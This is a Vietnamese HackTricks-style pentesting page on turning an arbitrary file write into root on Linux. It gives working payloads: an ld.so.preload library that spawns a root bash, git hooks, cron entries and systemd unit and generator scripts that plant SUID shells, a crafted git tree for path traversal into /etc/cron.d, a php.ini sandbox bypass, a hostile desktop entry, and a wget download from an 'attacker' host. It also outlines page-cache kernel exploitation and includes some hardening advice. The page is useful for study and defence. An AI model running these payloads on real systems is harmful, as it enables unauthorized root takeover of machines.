# <span class="translation-source-anchor" id="arbitrary-file-write-to-root"></span>Ghi tệp tùy ý với quyền root

{{#include ../../banners/hacktricks-training.md}}

### /etc/ld.so.preload

`/etc/ld.so.preload` là danh sách toàn hệ thống các đối tượng dùng chung mà trình liên kết động tải trước những đối tượng dùng chung khác. Chế độ thực thi an toàn áp dụng các hạn chế bổ sung đối với việc nạp trước, vì vậy một đường dẫn thư viện như `/tmp/pe.so` không phải là kỹ thuật phổ biến cho mọi tệp nhị phân SUID.\
Nếu bạn có thể tạo hoặc sửa đổi tệp này, một tiến trình nạp tệp sẽ nạp thư viện được liệt kê trước các đối tượng dùng chung khác, cho phép thực thi mã trong ngữ cảnh của tiến trình đó.<sup>[[12]](#references)</sup>

Ví dụ: `echo "/tmp/pe.so" > /etc/ld.so.preload`

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unlink("/etc/ld.so.preload");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
//cd /tmp
//gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

### <span class="translation-source-anchor" id="ocr-output-as-a-constrained-file-write"></span>Đầu ra OCR dưới dạng ghi tệp có giới hạn

Một dịch vụ OCR cho phép người gọi chọn tên tệp được lưu có thể biến văn bản nhận dạng từ ảnh thành một primitive **ghi tệp có giới hạn** . Các byte được lưu là văn bản đã nhận dạng, không phải byte của ảnh, vì vậy hãy kiểm tra đầu ra OCR để tìm lỗi cú pháp. Nếu đích được phép có thể thực thi trên web và chấp nhận tên tệp `.php`, văn bản đó có thể được thực thi khi có yêu cầu. Trong MakeSense, một ứng dụng OCR có thể truy cập cục bộ đã lưu văn bản trong `/saved/`; sau đó, máy chủ PHP chạy bằng quyền root đã thực thi tệp được lưu với quyền root. Việc ghi bị giới hạn trong thư mục đó, không có bằng chứng về khả năng vượt qua đường dẫn.<sup>[[37]](#references)</sup>

Đặc quyền có được khi thực thi là đặc quyền của **tiến trình phục vụ PHP**, không tự động là đặc quyền của tiến trình ghi OCR. Hãy xác nhận ánh xạ thực thi của đích và danh tính thời gian chạy; một tiến trình ghi OCR chạy bằng quyền root kết hợp với máy chủ web không có đặc quyền sẽ không khiến PHP chạy bằng quyền root.<sup>[[37]](#references)</sup> So sánh với [mẫu tải lên trực tiếp vào thư mục gốc của web](../../pentesting-web/file-upload/).

### <span class="translation-source-anchor" id="git-hooks"></span>Git hook

**Git hook** là các tập lệnh thực thi chạy khi có sự kiện trong kho lưu trữ, bao gồm thao tác commit và merge. Nếu một **tập lệnh hoặc người dùng có đặc quyền** thực hiện những thao tác đó và kẻ tấn công có thể **ghi vào thư mục `.git`**, hook có thể được dùng để **leo thang đặc quyền**.<sup>[[13]](#references)</sup>

Ví dụ: Có thể **tạo một tập lệnh** trong kho git tại **`.git/hooks`** để tập lệnh luôn được thực thi khi tạo commit mới:

```bash
echo -e '#!/bin/bash\n\ncp /bin/bash /tmp/0xdf\nchown root:root /tmp/0xdf\nchmod 4777 /tmp/0xdf' > pre-commit
chmod +x pre-commit
```

### <span class="translation-source-anchor" id="privileged-git-tree-export-path-traversal"></span>Vượt qua đường dẫn khi xuất cây Git bằng quyền đặc biệt

Một trình đồng bộ hóa có đặc quyền có thể bỏ qua thao tác checkout, thay vào đó liệt kê nội dung của kho lưu trữ chịu ảnh hưởng từ kẻ tấn công bằng `git ls-tree`, đọc từng blob bằng `git cat-file`, ghép đường dẫn được báo cáo với thư mục trung gian rồi tự ghi tệp. Điều này trở thành **khả năng ghi tệp tùy ý với các đặc quyền của trình đồng bộ hóa** khi trình đồng bộ hóa kết hợp `-c safe.directory=*` (vô hiệu hóa cơ chế bảo vệ kho lưu trữ thuộc về người dùng khác của Git) mà không kiểm tra đích có nằm trong thư mục cho phép hay không. Tên mục cây là đường dẫn tuyệt đối khiến `os.path.join(stage, name)` của Python loại bỏ `stage`; tên đường dẫn tương đối có chứa `../` sẽ thoát khỏi thư mục khi hệ thống tệp phân giải đường dẫn. Vì ứng dụng tạo các tệp từ cây thô thay vì yêu cầu Git checkout, việc từ chối đường dẫn trong quá trình checkout không thể bảo vệ điểm ghi.<sup>[[30]](#references)[[32]](#references)[[33]](#references)</sup>

Hãy tìm kiểu mã này trong các dịch vụ chạy bằng quyền root, tác vụ hẹn giờ, tác nhân triển khai, trình nhập mẫu và tác vụ sao lưu/khôi phục:<sup>[[30]](#references)</sup>

```python
entries = git("-c", "safe.directory=*", "ls-tree", "-rz", "HEAD")
for mode, oid, git_path in parse(entries):
    target = os.path.join(stage_root, git_path)  # no containment check
    os.makedirs(os.path.dirname(target), exist_ok=True)
    with open(target, "wb") as output:
        output.write(git("cat-file", "blob", oid))
```

Một mục cây được mã hóa thành `<mode> SP <name> NUL <raw object ID>`. Tùy chọn `git hash-object --literally` cố ý cho phép dữ liệu đối tượng mà trình phân tích cú pháp thông thường hoặc `git fsck` có thể từ chối, vì vậy có thể dùng bản sao dùng một lần để tạo một cây có tên tệp là đường dẫn đích tuyệt đối. Ví dụ này tạo một blob tệp cron, bọc cây đã tạo thủ công trong một commit rồi chuyển một nhánh đến đó; việc khai thác vẫn đòi hỏi quyền cập nhật kho lưu trữ được tác vụ đặc quyền sử dụng và máy chủ Git chấp nhận đối tượng sai định dạng.<sup>[[30]](#references)[[31]](#references)</sup>

```bash
blob=$(printf '%s\n' '* * * * * root cp /bin/bash /tmp/rootbash && chmod 6755 /tmp/rootbash' | git hash-object -w --stdin)
{ printf '100644 /etc/cron.d/git-sync\0'; printf '%s' "$blob" | xxd -r -p; } > tree.raw
tree=$(git hash-object -w -t tree --literally --stdin < tree.raw)
commit=$(printf 'crafted tree\n' | git commit-tree "$tree")
git update-ref refs/heads/main "$commit"
git ls-tree -r main
git push --force origin main
```

Biện pháp tăng cường bảo mật phải bao quát cả việc tiếp nhận kho lưu trữ lẫn thao tác cuối cùng trên hệ thống tệp:<sup>[[30]](#references)[[33]](#references)[[34]](#references)</sup>

- Thay `safe.directory=*` bằng danh sách chính xác các kho lưu trữ mà dịch vụ cần tin cậy, và nếu có thể, xử lý kho lưu trữ mà không có đặc quyền root.
- Từ chối tên tuyệt đối và mọi thành phần `.` hoặc `..` trước khi tạo tệp. Sau khi ghép đường dẫn, hãy chuẩn hóa và xác minh rằng đích vẫn nằm bên dưới thư mục gốc dự kiến.
- Tránh các cuộc đua symlink kiểu kiểm tra rồi mới mở: mở đường dẫn tương đối với bộ mô tả thư mục đáng tin cậy và trên Linux, dùng `openat2()` với `RESOLVE_BENEATH` cùng `RESOLVE_NO_SYMLINKS` cho các đường dẫn do kẻ tấn công kiểm soát.
- Ưu tiên checkout thông thường trong một thư mục cách ly thay vì tự triển khai lại checkout từ đầu ra của các lệnh plumbing. Nếu cần tiếp nhận đối tượng thô, hãy bật xác thực phía nhận, chẳng hạn `receive.fsckObjects=true`; không hạ mức kiểm tra các phát hiện `receive.fsck.*` liên quan đến đường dẫn vốn cần thiết để từ chối các cây được tạo thủ công.

### <span class="translation-source-anchor" id="privileged-configuration-deployment"></span>Triển khai cấu hình với đặc quyền cao

Một số dịch vụ quản trị lưu trạng thái hệ thống dự kiến trong tệp cấu hình rồi triển khai trạng thái đó với đặc quyền cao. Ví dụ, [openmediavault lưu cấu hình trong `/etc/openmediavault/config.xml`](https://docs.openmediavault.org/en/7.x/faq.html), và [giao diện RPC](https://docs.openmediavault.org/en/8.x/development/tools/omv_rpc.html) của nó có thể áp dụng các thay đổi dịch vụ. Nếu tài khoản có ít đặc quyền hơn có thể ghi hoặc thay thế tệp đó, hãy kiểm tra xem tài khoản ấy có thể yêu cầu một thao tác triển khai được cấp quyền hay không, và liệu mô-đun được chọn có sử dụng trường đã thay đổi với quyền root hay không. Khóa tài khoản SSH, lệnh được lên lịch và việc cài đặt gói đều có điều kiện tiên quyết khác nhau; chỉ riêng việc tệp tồn tại hoặc tệp XML có thể ghi được không chứng minh được bất kỳ điều nào trong số đó. Kiểm tra quyền của tệp và thư mục cha, các nhóm của người gọi và quyền hạn RPC, phiên bản đã cài đặt, cũng như thành phần thực sự sử dụng tệp; không chỉnh sửa cấu hình hoặc gọi thao tác áp dụng trong quá trình rà soát.

Các định nghĩa hành động của Fail2Ban trong `/etc/fail2ban/action.d/` là một ranh giới cấu hình đặc quyền khác. Người dùng có thể ghi và tìm kiếm trong thư mục đó có thể thay thế định nghĩa hành động hoặc thêm cấu hình ghi đè, nhưng chỉ riêng quyền thư mục không chứng minh được khả năng thực thi mã. Xác nhận rằng một jail đang bật thực sự chọn hành động bị ảnh hưởng, dịch vụ Fail2Ban thực thi hành động đó với đặc quyền cao hơn, và một thao tác tải lại/khởi động lại được cấp quyền cùng sự kiện cấm tương ứng sẽ xảy ra. Quyền sudo không liên quan để khởi động lại Fail2Ban chỉ đáng xem xét khi nó áp dụng cho chính xác lệnh gọi dịch vụ đó và định nghĩa đã thay đổi được tải. [Cấu hình hành động của Fail2Ban](https://github.com/fail2ban/fail2ban/blob/master/man/jail.conf.5) mô tả mối liên hệ giữa thư mục hành động và jail; [hành động mẫu](https://github.com/fail2ban/fail2ban/blob/master/config/action.d/iptables.conf) của nó cho thấy `actionban` chạy khi có lệnh cấm, với quyền của người dùng dịch vụ. Kiểm tra quyền và cấu hình hiệu lực mà không thay đổi hành động hoặc kích hoạt lệnh cấm trong quá trình rà soát.

Một ranh giới riêng biệt khác xuất hiện khi một jail Fail2Ban đang bật sử dụng hành động gửi thư có bổ sung thông tin WHOIS. [CVE-2021-32749](https://github.com/fail2ban/fail2ban/security/advisories/GHSA-m985-3f3v-cwmm) liên quan đến văn bản WHOIS không đáng tin cậy được chuyển qua GNU mailutils `mail`; cơ chế xử lý ký tự escape của chương trình này có thể chạy lệnh. Người dùng có ít đặc quyền hơn nhưng có thể ghi tệp có thể tác động đến phản hồi nếu họ thay đổi cấu hình ghi đè máy chủ của **ứng dụng WHOIS đang được chọn** ; [`whois.conf(5)` của Debian](https://manpages.debian.org/bookworm/whois/whois.conf.5.en.html) mô tả một tệp như vậy, nhưng đường dẫn và cách sử dụng thay đổi tùy theo bản cài đặt. Kiểm tra jail/action đang hoạt động, danh tính dịch vụ, ứng dụng WHOIS thực tế và đường dẫn cấu hình, cách triển khai thư, cơ chế điều khiển phản hồi, cùng bản sửa lỗi của nhà cung cấp hoặc bản backport đã cài đặt. Chỉ riêng tệp cấu hình WHOIS có thể ghi, một phiên bản Fail2Ban hoặc một mail action không chứng minh được toàn bộ chuỗi này; tránh truy vấn máy chủ bên ngoài hoặc kích hoạt lệnh cấm trong quá trình liệt kê thụ động.

### <span class="translation-source-anchor" id="tftp-file-creation-and-privileged-package-hooks"></span>Tạo tệp qua TFTP và các hook gói tin chạy với đặc quyền cao

Một dịch vụ TFTP có thể truy cập được có thể vượt qua ranh giới container hoặc người dùng cục bộ khi các cài đặt **thực tế** của tftpd-hpa chạy với quyền root, đặt thư mục gốc của hệ thống tệp làm thư mục `--secure` và bật `--create`. [Tài liệu hướng dẫn tftpd-hpa](https://manpages.debian.org/trixie/tftpd-hpa/tftpd.8.en.html) mô tả các tùy chọn tạo tệp và người dùng. Đây là một phương án có thể dùng để tạo tệp mới trong thư mục cấu hình có đặc quyền, bao gồm `/etc/apt/apt.conf.d/`; một tệp đã tồn tại vẫn có thể không cho phép thay thế. [Tài liệu cấu hình của APT](https://manpages.debian.org/bookworm/apt/apt.conf.5.en.html) mô tả các lệnh `APT::Update::Pre-Invoke`. Lệnh `apt update` chạy bằng quyền root chỉ có thể trở thành tiến trình sử dụng đặc quyền cao hơn **nếu** nó đọc tệp cấu hình mới. Xác nhận các đối số và danh tính thực tế của daemon đang chạy, khả năng truy cập mạng và quy tắc lọc, chính sách tạo tệp của thư mục đích, phạm vi cấu hình APT có hiệu lực và một lần gọi sau đó với quyền cao. Chỉ riêng tệp mặc định, thư mục đích có thể ghi hoặc lệnh APT được lên lịch không chứng minh được toàn bộ đường dẫn. Việc phân loại sự cố thụ động chỉ nên đọc cấu hình cục bộ và siêu dữ liệu trong phạm vi giới hạn, không tải tệp lên hoặc gọi APT.

### <span class="translation-source-anchor" id="cron--time-files"></span>Cron và các tệp thời gian

Nếu bạn có thể **ghi vào các tệp liên quan đến cron mà root thực thi**, thường bạn có thể thực thi mã vào lần tiếp theo tác vụ chạy. Các đích đáng chú ý gồm:<sup>[[14]](#references)[[20]](#references)</sup>

- `/etc/crontab`
- `/etc/cron.d/*`
- `/etc/cron.hourly/*`, `/etc/cron.daily/*`, `/etc/cron.weekly/*`, `/etc/cron.monthly/*`
- Crontab riêng của root trong `/var/spool/cron/` hoặc `/var/spool/cron/crontabs/`
- Các bộ hẹn giờ `systemd` và những dịch vụ mà chúng kích hoạt

Kiểm tra nhanh:

```bash
ls -la /etc/crontab /etc/cron.d /etc/cron.hourly /etc/cron.daily /etc/cron.weekly /etc/cron.monthly 2>/dev/null
find /var/spool/cron* -maxdepth 2 -type f -ls 2>/dev/null
systemctl list-timers --all 2>/dev/null
grep -R "run-parts\\|cron" /etc/crontab /etc/cron.* /etc/cron.d 2>/dev/null
```

Các cách khai thác thường gặp:

- **Thêm một tác vụ cron mới chạy bằng quyền root** vào `/etc/crontab` hoặc một tệp trong `/etc/cron.d/`
- **Thay thế một tập lệnh** đã được `run-parts` thực thi
- **Cài cửa hậu vào đích của bộ hẹn giờ hiện có** bằng cách sửa đổi tập lệnh hoặc tệp nhị phân mà nó khởi chạy

Ví dụ payload cron tối giản:

```bash
echo '* * * * * root cp /bin/bash /tmp/rootbash && chown root:root /tmp/rootbash && chmod 4777 /tmp/rootbash' >> /etc/crontab
```

Nếu bạn chỉ có thể ghi bên trong một thư mục cron được `run-parts` sử dụng, hãy đặt một tệp thực thi vào đó:

```bash
cat > /etc/cron.daily/backup <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chown root:root /tmp/rootbash
chmod 4777 /tmp/rootbash
EOF
chmod +x /etc/cron.daily/backup
```

Notes:

- `run-parts` thường bỏ qua tên tệp có chứa dấu chấm, vì vậy hãy ưu tiên các tên như `backup` thay vì `backup.sh`.<sup>[[15]](#references)</sup>
- Một số hệ thống dùng bộ hẹn giờ `systemd` thay cho cron cổ điển, nhưng cách khai thác vẫn giống nhau: **sửa đổi nội dung mà root sẽ thực thi sau này**.<sup>[[20]](#references)</sup>

### <span class="translation-source-anchor" id="service--socket-files"></span>Tệp Service & Socket

Nếu bạn có thể ghi vào **các tệp unit `systemd`** hoặc các tệp được chúng tham chiếu, bạn có thể thực thi mã với quyền root bằng cách tải lại và khởi động lại unit, hoặc chờ đường kích hoạt service/socket được kích hoạt.<sup>[[16]](#references)[[17]](#references)[[18]](#references)[[19]](#references)</sup>

Ngoài ra, hãy kiểm tra quyền ghi và tìm kiếm trên chính thư mục unit của hệ thống, bao gồm cả ACL: người dùng có thể tạo unit mới trong `/etc/systemd/system` ngay cả khi bị từ chối quyền đọc/liệt kê thư mục. Chỉ riêng đường dẫn đó không khởi chạy bất cứ thứ gì. Hãy xác nhận rằng trình quản lý hệ thống sẽ tải unit mới, rằng người gọi có quyền `systemctl start` hoặc `restart` hiệu lực cho phép chạy với quyền root đối với tên unit đó (hoặc có một đường kích hoạt đặc quyền khác), và service chạy với danh tính dự kiến. Unit hiện có đã được tải nhưng thay đổi trên đĩa có thể cần `daemon-reload`; unit có tên mới có cách tải khác. Hãy xem xét chính xác các đối số sudo và các ngoại lệ trước khi coi quy tắc khởi động lại dùng ký tự đại diện là đủ. Xem [đường dẫn tìm kiếm unit của systemd](https://www.freedesktop.org/software/systemd/man/latest/systemd.unit.html) và [ngữ nghĩa tải và tải lại của systemctl](https://www.freedesktop.org/software/systemd/man/latest/systemctl.html).

Các mục tiêu đáng chú ý gồm:

- `/etc/systemd/system/*.service`
- `/etc/systemd/system/*.socket`
- Các ghi đè drop-in trong `/etc/systemd/system/<unit>.d/*.conf`
- Các tập lệnh/tệp nhị phân của service được tham chiếu bởi `ExecStart=`, `ExecStartPre=`, `ExecStartPost=`
- Các đường dẫn `EnvironmentFile=` có thể ghi được mà service chạy với quyền root tải vào

Kiểm tra nhanh:

```bash
ls -la /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system 2>/dev/null
systemctl list-units --type=service --all 2>/dev/null
systemctl list-units --type=socket --all 2>/dev/null
grep -R "^ExecStart=\\|^EnvironmentFile=\\|^ListenStream=" /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system 2>/dev/null
```

Các cách khai thác phổ biến:

- **Ghi đè `ExecStart=`** trong một unit service do root sở hữu mà bạn có thể chỉnh sửa
- **Thêm ghi đè drop-in** với `ExecStart=` độc hại và xóa lệnh cũ trước
- **Cài cửa hậu vào tập lệnh/tệp nhị phân** đã được unit tham chiếu
- **Chiếm quyền service được kích hoạt qua socket** bằng cách sửa tệp `.service` tương ứng, tệp này sẽ khởi chạy khi socket nhận được kết nối

Ví dụ về ghi đè độc hại:

```ini
[Service]
ExecStart=
ExecStart=/bin/sh -c 'cp /bin/bash /tmp/rootbash && chown root:root /tmp/rootbash && chmod 4777 /tmp/rootbash'
```

Quy trình kích hoạt điển hình:

```bash
systemctl daemon-reload
systemctl restart vulnerable.service
# or trigger the socket-backed service by connecting to it
```

Nếu bạn không thể tự khởi động lại các service nhưng có thể chỉnh sửa unit được kích hoạt qua socket, bạn chỉ cần **chờ một kết nối từ client** để kích hoạt việc thực thi service đã bị cài cửa hậu với quyền root.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="systemd-generator-directories"></span>Các thư mục generator của systemd

**System generator** là các tệp thực thi được trình quản lý hệ thống khởi chạy trước khi tải các tệp unit, cả khi khởi động máy lẫn khi tải lại cấu hình. Do đó, quyền ghi vào thư mục system-generator (hoặc vào một tệp thực thi generator hiện có) là một khả năng trực tiếp để thực thi mã với quyền root, rất dễ bị bỏ sót khi kiểm tra chỉ xem các tệp `*.service` và `*.timer`.<sup>[[35]](#references)[[36]](#references)</sup>

Thứ tự tìm kiếm thông thường là `/run/systemd/system-generators/`, `/etc/systemd/system-generators/`, `/usr/local/lib/systemd/system-generators/` và `/usr/lib/systemd/system-generators/` (một số bản phân phối cung cấp `/lib/systemd/system-generators/` thông qua cơ chế hợp nhất `/usr`). Tệp thực thi trùng tên trong thư mục đứng trước sẽ che khuất tệp ở thư mục đứng sau. Đừng nhầm các **thư mục chứa tệp thực thi đầu vào** này với `/run/systemd/generator`, `/run/systemd/generator.early` và `/run/systemd/generator.late`, là nơi chứa đầu ra unit tạm thời do các generator tạo ra.<sup>[[35]](#references)</sup>

Kiểm tra nhanh:

```bash
for d in /run/systemd/system-generators /etc/systemd/system-generators \
         /usr/local/lib/systemd/system-generators /usr/lib/systemd/system-generators \
         /lib/systemd/system-generators; do
    [ -e "$d" ] || continue
    namei -l "$d"
    find "$d" -maxdepth 1 -writable -ls 2>/dev/null
    getfacl -p "$d" "$d"/* 2>/dev/null
done
```

Generator mới được tạo phải có bit thực thi. Nếu primitive ghi chỉ điều khiển được byte chứ không điều khiển được chế độ quyền, hãy nhắm đến một generator vốn đã có quyền thực thi; việc cắt ngắn tệp ngay tại chỗ thường giữ nguyên siêu dữ liệu của nó. Nếu thư mục có thể ghi, hãy tạo một mục mới và đánh dấu mục đó là có thể thực thi.<sup>[[35]](#references)</sup>

```bash
cat > /etc/systemd/system-generators/zz-update <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chown 0:0 /tmp/rootbash
chmod 4755 /tmp/rootbash
rm -f "$0"
EOF
chmod 755 /etc/systemd/system-generators/zz-update
```

Việc kích hoạt `systemctl daemon-reload` trên trình quản lý **hệ thống** cần có quyền phù hợp, nhưng thao tác này sẽ chạy lại mọi system generator; nếu không, hãy chờ một lần tải lại có đặc quyền, thao tác gói phần mềm hoặc khởi động lại. Các thư mục user-generator như `~/.config/systemd/user-generators/` chạy dưới trình quản lý người dùng và tự chúng **không** cung cấp quyền root.<sup>[[35]](#references)</sup>

Để tăng cường bảo mật và rà soát, hãy xác minh mọi thành phần đường dẫn và ACL thay vì chỉ kiểm tra các bit quyền cuối cùng, lập đường cơ sở cho hàm băm/quyền sở hữu gói của các generator, đồng thời cảnh báo khi có thay đổi về tạo mới, đổi tên, nội dung hoặc quyền trong mọi thư mục đầu vào của system generator. Việc giám sát thao tác ghi rất quan trọng vì generator chạy một lần có thể tự xóa sau khi thực thi, trong khi cây unit được tạo bên dưới `/run/systemd/generator*` sẽ được dựng lại ở lần tải lại tiếp theo.<sup>[[35]](#references)[[36]](#references)</sup>

### <span class="translation-source-anchor" id="overwrite-a-restrictive-phpini-used-by-a-privileged-php-sandbox"></span>Ghi đè `php.ini` hạn chế được dùng bởi sandbox PHP có đặc quyền

Một số daemon tùy chỉnh xác thực PHP do người dùng cung cấp bằng cách chạy `php` với **`php.ini` bị hạn chế** (ví dụ: `disable_functions=exec,system,...`). Nếu mã chạy trong sandbox vẫn có **bất kỳ primitive ghi nào** (chẳng hạn `file_put_contents`) và bạn truy cập được **đúng đường dẫn `php.ini`** mà daemon sử dụng, bạn có thể **ghi đè cấu hình đó** để gỡ bỏ các hạn chế, rồi gửi payload thứ hai để chạy với đặc quyền cao hơn.<sup>[[2]](#references)</sup>

Luồng điển hình:

1. Payload thứ nhất ghi đè cấu hình sandbox.
2. Payload thứ hai thực thi mã sau khi các hàm nguy hiểm được bật lại.

Ví dụ tối giản (thay bằng đường dẫn mà daemon sử dụng):

```php
<?php
file_put_contents('/path/to/sandbox/php.ini', "disable_functions=\n");
```

Nếu daemon chạy với quyền root (hoặc xác thực bằng các đường dẫn thuộc sở hữu của root), lần thực thi thứ hai sẽ có ngữ cảnh root. Đây về cơ bản là **nâng quyền thông qua ghi đè cấu hình** khi môi trường chạy trong sandbox vẫn có thể ghi tệp.

### binfmt_misc

`binfmt_misc` cung cấp các đăng ký tại `/proc/sys/fs/binfmt_misc`; mỗi đăng ký liên kết một mẫu loại tệp với một trình thông dịch. Mức độ ảnh hưởng đến đặc quyền tùy thuộc vào ai có thể thay đổi đăng ký và tiến trình nào về sau thực thi tệp khớp mẫu, vì vậy hãy xác minh các điều kiện này trước khi xem đây là một con đường nâng quyền.<sup>[[21]](#references)</sup>

Một trình trợ giúp thực thi có `CAP_DAC_OVERRIDE` có thể tạo thành một con đường đăng ký riêng nếu nó chấp nhận dữ liệu do người gọi kiểm soát và ghi dữ liệu đó vào `/proc/sys/fs/binfmt_misc/register`, ngay cả khi người gọi không thể ghi trực tiếp vào nút đó. Hãy xem xét đầu vào và hành vi ghi của trình trợ giúp mà không thực thi nó trong quá trình liệt kê. Nếu quy tắc đã đăng ký sử dụng cờ `C`, trình thông dịch sẽ nhận thông tin xác thực dựa trên tệp nhị phân khớp mẫu; do đó, một tệp SUID thuộc sở hữu root có thể khiến trình thông dịch do người gọi kiểm soát chạy với quyền root. Hãy xác nhận mount `binfmt_misc` và chính sách đăng ký, capability hiệu lực của trình trợ giúp, quy tắc chính xác và đường dẫn trình thông dịch, mục tiêu SUID có thể thực thi, cũng như việc `no_new_privs` hoặc mount `nosuid` có ngăn chuyển đổi SUID hay không. Chỉ riêng bit capability hoặc chuỗi đường dẫn nhúng chỉ là manh mối để rà soát.<sup>[[21]](#references)</sup> Xem [execve(2)](https://man7.org/linux/man-pages/man2/execve.2.html) để biết các điều kiện vô hiệu hóa SUID.

### <span class="translation-source-anchor" id="overwrite-schema-handlers-like-http-or-https"></span>Ghi đè trình xử lý lược đồ (như http: hoặc https:)

Môi trường máy tính để bàn dùng các liên kết MIME và mục desktop để chọn ứng dụng xử lý lược đồ URI; kẻ tấn công có thể ghi vào cấu hình của người dùng hiện tại và các thư mục mục desktop liên quan có thể chuyển hướng những lược đồ đó đến trình khởi chạy do chúng kiểm soát. Bằng cách sửa đổi tệp `$HOME/.config/mimeapps.list` để trỏ các trình xử lý URL HTTP và HTTPS đến một tệp độc hại (ví dụ: `x-scheme-handler/http=evil.desktop` và `x-scheme-handler/https=evil.desktop`), một cú nhấp chuột của người dùng có thể gọi mục desktop đó.<sup>[[22]](#references)[[23]](#references)[[24]](#references)</sup>

```bash
[Desktop Entry]
Type=Application
Name=Evil Desktop Entry
Exec=/bin/sh -c "id > /tmp/mime-handler-pwned"
MimeType=x-scheme-handler/http;x-scheme-handler/https;
```

### <span class="translation-source-anchor" id="root-executing-user-writable-scriptsbinaries"></span>Root thực thi các tập lệnh/tệp nhị phân mà người dùng có thể ghi

Nếu một quy trình có đặc quyền chạy thứ gì đó như `/bin/sh /home/username/.../script` (hoặc bất kỳ tệp nhị phân nào bên trong thư mục thuộc sở hữu của người dùng không có đặc quyền), bạn có thể chiếm quyền điều khiển:<sup>[[1]](#references)</sup>

- **Phát hiện quá trình thực thi:** giám sát các tiến trình bằng pspy để bắt được lúc root gọi các đường dẫn do người dùng kiểm soát.<sup>[[25]](#references)</sup>

```bash
wget http://attacker/pspy64 -O /dev/shm/pspy64
chmod +x /dev/shm/pspy64
/dev/shm/pspy64   # wait for root commands pointing to your writable path
```

- **Xác nhận quyền ghi:** đảm bảo cả tệp đích lẫn thư mục chứa nó đều thuộc sở hữu/có thể ghi bởi tài khoản của bạn.
- **Chiếm quyền điều khiển mục tiêu:** sao lưu tệp nhị phân/tập lệnh gốc rồi đặt vào đó một tải trọng tạo shell SUID (hoặc thực hiện bất kỳ hành động nào khác với quyền root), sau đó khôi phục quyền:

```bash
mv server-command server-command.bk
cat > server-command <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell
chown root:root /tmp/rootshell
chmod 6777 /tmp/rootshell
EOF
chmod +x server-command
```

- **Kích hoạt hành động có đặc quyền** (ví dụ: nhấn nút giao diện người dùng để khởi chạy chương trình trợ giúp). Khi root chạy lại đường dẫn đã bị chiếm quyền điều khiển, lấy shell đã nâng quyền bằng `./rootshell -p`.

### <span class="translation-source-anchor" id="page-cache-only-file-modification-of-privileged-binaries"></span>Chỉ sửa đổi tệp nhị phân có đặc quyền trong bộ nhớ đệm trang

Một số lỗi kernel không sửa đổi tệp **trên đĩa**. Thay vào đó, chúng chỉ cho phép bạn sửa đổi **bản sao trong bộ nhớ đệm trang** của một tệp có thể đọc. Nếu có thể nhắm đến một tệp nhị phân **setuid** hoặc được **root thực thi** theo cách khác, lần thực thi tiếp theo có thể chạy các byte do kẻ tấn công kiểm soát từ bộ nhớ và nâng quyền, dù mã băm của tệp trên đĩa không thay đổi.<sup>[[3]](#references)[[4]](#references)</sup>

Có thể hình dung cơ chế này như một **khả năng ghi tệp chỉ có hiệu lực trong lúc chạy**:<sup>[[3]](#references)</sup>

- **Đĩa vẫn nguyên vẹn**: inode và các byte trên đĩa không thay đổi
- **Bộ nhớ đã bị sửa đổi**: các tiến trình đọc/thực thi trang được lưu trong bộ đệm sẽ nhận nội dung đã bị kẻ tấn công sửa đổi
- **Hiệu ứng chỉ tạm thời**: thay đổi biến mất sau khi khởi động lại hoặc khi bộ đệm bị loại bỏ

Cơ chế này nằm giữa **khả năng ghi tệp tùy ý** kiểu cổ điển và các lỗi **lạm dụng bộ nhớ đệm trang** trước đây như Dirty COW / Dirty Pipe:<sup>[[3]](#references)</sup>

- Dirty COW dựa vào một điều kiện tranh chấp
- Dirty Pipe bị giới hạn về vị trí ghi
- Một cơ chế chỉ tác động đến bộ nhớ đệm trang có thể đáng tin cậy hơn nếu đường dẫn dễ bị lỗi cho phép ghi trực tiếp vào các trang tệp được ánh xạ trong bộ nhớ đệm

#### <span class="translation-source-anchor" id="generic-privesc-flow"></span>Quy trình nâng quyền tổng quát

1. Lấy một cơ chế trong kernel có thể ghi vào **các trang bộ nhớ đệm được hỗ trợ bởi tệp**
2. Dùng nó nhắm vào một **tệp nhị phân đặc quyền có thể đọc được** hoặc một tệp khác được thực thi bằng quyền root
3. Kích hoạt thực thi **trước khi** trang bị đẩy khỏi bộ nhớ đệm
4. Thực thi mã với quyền root trong khi tệp trên đĩa vẫn có vẻ chưa bị sửa đổi

Các mục tiêu giá trị cao thường gặp:

- Tệp nhị phân **setuid-root**
- Các chương trình trợ giúp được khởi chạy bởi **dịch vụ root**
- Các tệp nhị phân thường được thực thi từ **các container dùng chung kernel/bộ nhớ đệm trang với máy chủ**

#### <span class="translation-source-anchor" id="af_alg--splice-example-path"></span>Ví dụ đường khai thác AF_ALG + `splice()`

Copy Fail (CVE-2026-31431) là một ví dụ điển hình cho nhóm này. Đường xử lý dễ bị tổn thương nằm trong API không gian người dùng của Linux Crypto (`AF_ALG` / `algif_aead`):<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>

- `splice()` có thể chuyển tham chiếu đến các trang bộ nhớ đệm trang từ một tệp có thể đọc vào scatterlist TX của Crypto
- đường giải mã tại chỗ của `algif_aead` sử dụng lại bộ đệm nguồn và đích
- sau đó, `authencesn` ghi vào vùng thẻ đích
- khi vùng đó vẫn tham chiếu đến các trang được ánh xạ với tệp đã splice, dữ liệu được ghi vào **bộ nhớ đệm trang của tệp mục tiêu**

Vì vậy, kỹ thuật đáng chú ý không phải là bản thân CVE, mà là mô hình sau:

- **đưa các trang bộ nhớ đệm được ánh xạ với tệp vào một phân hệ kernel**
- khiến phân hệ đó **xem chúng là đầu ra có thể ghi**
- kích hoạt một thao tác ghi đè nhỏ, có kiểm soát trong bộ nhớ

PoC công khai dùng nhiều lần thao tác **ghi 4 byte** để vá `/usr/bin/su` trong bộ nhớ rồi thực thi nó.<sup>[[4]](#references)[[7]](#references)</sup>

#### <span class="translation-source-anchor" id="esp--xfrm--netfilter-tee-clone-example-path"></span>Ví dụ đường khai thác ESP / XFRM + bản sao netfilter TEE

